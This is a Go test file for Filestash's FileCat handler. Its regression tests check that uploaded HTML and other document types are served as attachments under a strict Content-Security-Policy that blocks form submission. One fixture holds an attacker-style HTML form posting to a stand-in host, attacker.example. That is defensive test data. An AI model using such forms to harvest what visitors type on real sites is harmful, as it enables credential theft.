package ctrl

import (
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"testing"
	"time"

	. "github.com/mickael-kerjean/filestash/server/common"
)

func catHeaders(contentType string, disableCSP bool, name string) http.Header {
	h := http.Header{}
	h.Set("Content-Type", contentType)
	setCatSecurityHeaders(h, disableCSP, name)
	return h
}

// Regression test: an HTML file was served inline on the portal's origin, so a link to it
// showed an attacker's sign-in form under the portal's domain.
func TestCatServesDocumentTypesAsAttachment(t *testing.T) {
	for _, ct := range []string{
		"text/html", "text/html; charset=utf-8", "TEXT/HTML", "application/xhtml+xml",
		"image/svg+xml", "text/xml", "application/xml", "application/rss+xml",
		"application/atom+xml", "application/json", "application/octet-stream", "",
	} {
		if got := catHeaders(ct, false, "").Get("Content-Disposition"); got != "attachment" {
			t.Errorf("%q: Content-Disposition = %q, want attachment", ct, got)
		}
	}
}

func TestCatServesPassiveTypesInline(t *testing.T) {
	for _, ct := range []string{"text/plain", "text/plain; charset=utf-8", "image/png", "image/webp", "application/pdf", "video/mp4", "audio/mpeg"} {
		if got := catHeaders(ct, false, "").Get("Content-Disposition"); got != "" {
			t.Errorf("%q: Content-Disposition = %q, want none", ct, got)
		}
	}
}

func TestCatNamedDownloadKeepsItsName(t *testing.T) {
	if got := catHeaders("text/html", false, "report.html").Get("Content-Disposition"); got != `attachment; filename="report.html"` {
		t.Fatalf("Content-Disposition = %q", got)
	}
}

// Regression test: the policy did not set form-action, so a served page could post what a
// visitor typed to any server.
func TestCatPolicyBlocksFormSubmission(t *testing.T) {
	csp := catHeaders("text/html", false, "").Get("Content-Security-Policy")
	if !strings.Contains(csp, "form-action 'none'") {
		t.Fatalf("Content-Security-Policy = %q, want form-action 'none'", csp)
	}
	if !strings.Contains(csp, "default-src 'none'") {
		t.Fatalf("Content-Security-Policy = %q, want default-src 'none'", csp)
	}
}

func TestCatDocumentTypesStayAttachmentWhenCSPIsDisabled(t *testing.T) {
	h := catHeaders("text/html", true, "")
	if h.Get("Content-Security-Policy") != "" {
		t.Fatal("policy set while disable_csp is on")
	}
	if h.Get("Content-Disposition") != "attachment" {
		t.Fatal("HTML served inline while disable_csp is on")
	}
}

// fileInfo and catBackend are the smallest backend FileCat can read one file from.
type fileInfo struct{ size int64 }

func (f fileInfo) Name() string       { return "page.html" }
func (f fileInfo) Size() int64        { return f.size }
func (f fileInfo) Mode() os.FileMode  { return 0644 }
func (f fileInfo) ModTime() time.Time { return time.Unix(1700000000, 0) }
func (f fileInfo) IsDir() bool        { return false }
func (f fileInfo) Sys() interface{}   { return nil }

type catBackend struct{ body string }

func (b catBackend) Init(map[string]string, *App) (IBackend, error) { return b, nil }
func (b catBackend) Ls(string) ([]os.FileInfo, error)               { return nil, nil }
func (b catBackend) Stat(string) (os.FileInfo, error) {
	return fileInfo{int64(len(b.body))}, nil
}
func (b catBackend) Cat(string) (io.ReadCloser, error) {
	return io.NopCloser(strings.NewReader(b.body)), nil
}
func (b catBackend) Mkdir(string) error           { return nil }
func (b catBackend) Rm(string) error              { return nil }
func (b catBackend) Mv(string, string) error      { return nil }
func (b catBackend) Save(string, io.Reader) error { return nil }
func (b catBackend) Touch(string) error           { return nil }
func (b catBackend) LoginForm() Form              { return Form{} }

// FileCat itself, not only the helper, must send an uploaded HTML page as an attachment with
// the form-blocking policy.
func TestFileCatSendsUploadedPageAsAttachment(t *testing.T) {
	Config = NewConfiguration()
	ctx := &App{
		Backend: catBackend{body: `<form action="https://attacker.example/"><input name=p></form>`},
		Session: map[string]string{"path": "/home/hotel/"},
	}
	rec := httptest.NewRecorder()
	FileCat(ctx, rec, httptest.NewRequest(http.MethodGet, "/api/files/cat?path=%2Fpage.html", nil))

	if rec.Code != http.StatusOK {
		t.Fatalf("status = %d: %s", rec.Code, rec.Body.String())
	}
	if got := rec.Header().Get("Content-Disposition"); got != "attachment" {
		t.Fatalf("Content-Disposition = %q, want attachment", got)
	}
	if csp := rec.Header().Get("Content-Security-Policy"); !strings.Contains(csp, "form-action 'none'") {
		t.Fatalf("Content-Security-Policy = %q, want form-action 'none'", csp)
	}
}
